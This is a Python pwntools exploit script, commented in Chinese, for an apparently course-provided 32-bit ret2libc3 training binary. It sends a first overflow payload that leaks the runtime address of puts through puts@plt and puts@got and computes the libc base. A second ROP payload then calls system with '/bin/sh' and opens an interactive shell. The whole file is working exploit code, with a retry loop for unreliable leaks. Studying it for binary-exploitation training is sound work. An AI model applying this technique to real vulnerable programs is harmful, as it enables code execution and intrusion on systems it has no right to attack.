#!/usr/bin/env python3
"""ret2libc3：既无 system 也无 "/bin/sh"，先泄漏 libc 基址，再二次劫持。

目标
    ret/ret2libc3（i386，NX on / no canary / no PIE）

要素
    puts@plt = 0x08048460
    puts@got = 0x0804a018
    _start   = 0x080484d0
    本机 libc：/lib32/libc.so.6（glibc 2.39）

利用思路
    第一次：返回 puts@plt，参数为 puts@got，打印已解析的 libc 地址：
        [0x70 填充][puts@plt][_start][puts@got]
    puts 返回 _start，程序重新经 __libc_start_main 进入 main，可再发一次 payload。
        libc_base = puts 实际地址 - libc.symbols["puts"]
        system    = libc_base + libc.symbols["system"]
        binsh     = libc_base + next(libc.search(b"/bin/sh"))
    第二次：[0x70 填充][system][占位返回地址][binsh]

注意
    puts 遇 \\x00 会停止输出，地址中也可能含 \\x0a，故对泄漏值校验低 12 位
    （页内偏移固定）并自动重试；偏移须按本机 libc 计算，不能照抄课件 2.31 的数字。

运行：python src/exp_rop/ret2libc3.py
"""

from pathlib import Path

from pwn import ELF, context, flat, log, process, u32

ROOT = Path(__file__).resolve().parents[2]
BIN = ROOT / "ret" / "ret2libc3"

OFFSET = 0x70

PUTS_PLT = 0x08048460
PUTS_GOT = 0x0804A018
START = 0x080484D0

LIBC_PATH = "/lib32/libc.so.6"
BANNER = b"Can you find it !?"
MAX_TRY = 5

context.arch = "i386"
context.log_level = "info"


def stage1_payload() -> bytes:
    return flat(b"A" * OFFSET, PUTS_PLT, START, PUTS_GOT)


def stage2_payload(system: int, binsh: int) -> bytes:
    return flat(b"A" * OFFSET, system, 0xDEADBEEF, binsh)


def leak_puts(libc: ELF):
    """跑第一阶段并返回 (仍在运行的进程, puts 的真实地址)。"""
    page_off = libc.symbols["puts"] & 0xFFF

    for attempt in range(1, MAX_TRY + 1):
        p = process(str(BIN))
        p.recvuntil(BANNER)
        p.sendline(stage1_payload())

        raw = p.recv(4)
        if len(raw) != 4:
            log.warning("第 %d 次泄漏只收到 %d 字节，重试", attempt, len(raw))
            p.close()
            continue

        leak = u32(raw)
        p.recvline(timeout=2)          # 吃掉 puts 补的换行
        if leak & 0xFFF != page_off or leak < 0x10000000:
            log.warning("第 %d 次泄漏异常（%#x），重试", attempt, leak)
            p.close()
            continue
        return p, leak

    raise RuntimeError("libc 泄漏连续失败，检查 /proc/sys/kernel/randomize_va_space")


def main() -> None:
    libc = ELF(LIBC_PATH, checksec=False)

    p, leak = leak_puts(libc)
    libc_base = leak - libc.symbols["puts"]
    system = libc_base + libc.symbols["system"]
    binsh = libc_base + next(libc.search(b"/bin/sh"))
    log.success("puts=%#x  libc_base=%#x  system=%#x  binsh=%#x",
                leak, libc_base, system, binsh)

    p.recvuntil(BANNER)               # _start 重新跑回 main 的提示
    p.sendline(stage2_payload(system, binsh))
    p.interactive()


if __name__ == "__main__":
    main()
